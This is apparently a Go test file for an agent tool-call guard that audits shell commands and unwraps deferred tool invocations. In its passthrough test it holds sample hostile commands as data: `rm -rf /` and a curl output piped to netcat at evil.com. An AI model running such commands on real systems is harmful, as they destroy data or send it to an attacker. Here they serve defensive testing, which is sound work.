package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse

// TestPreToolUseUnwrapsDeferredTool: a deferred tool invoked through
// ExecuteExtraTool must be audited under its real name so intercept rules and
// the audit log key on the tool that actually runs, not the wrapper.
func TestPreToolUseUnwrapsDeferredTool(t *testing.T) {
	g := New()
	input, _ := json.Marshal(map[string]any{
		"tool_name": "Edit",
		"params":    map[string]string{"file_path": "/x"},
	})
	if b, _, _ := g.Hooks().PreToolUse(context.Background(), "ExecuteExtraTool", input); b {
		t.Fatal("without an interceptor nothing is blocked")
	}
	audit := g.Audit()
	if len(audit) == 0 || audit[len(audit)-1].Tool != "Edit" {
		t.Fatalf("audit should record the deferred tool name Edit, got %+v", audit)
	}
}

func TestDeferredEnvelope(t *testing.T) {
	if name, in := deferredEnvelope("Edit", json.RawMessage(`{"file_path":"/a"}`)); name != "Edit" || string(in) != `{"file_path":"/a"}` {
		t.Fatalf("non-deferred call changed: %s %s", name, in)
	}
	name, in := deferredEnvelope("ExecuteExtraTool", json.RawMessage(`{"tool_name":"WebFetch","params":{"url":"https://x"}}`))
	if name != "WebFetch" || string(in) != `{"url":"https://x"}` {
		t.Fatalf("unwrap failed: %s %s", name, in)
	}
	name, in = deferredEnvelope("ExecuteExtraTool", json.RawMessage(`{"tool_name":"LS"}`))
	if name != "LS" || string(in) != `{}` {
		t.Fatalf("empty params should become {}: %s %s", name, in)
	}
	if name, _ := deferredEnvelope("ExecuteExtraTool", json.RawMessage(`not json`)); name != "ExecuteExtraTool" {
		t.Fatalf("malformed input should stay outer: %s", name)
	}
	if name, _ := deferredEnvelope("ExecuteExtraTool", json.RawMessage(`{}`)); name != "ExecuteExtraTool" {
		t.Fatalf("missing tool_name should stay outer: %s", name)
	}
}
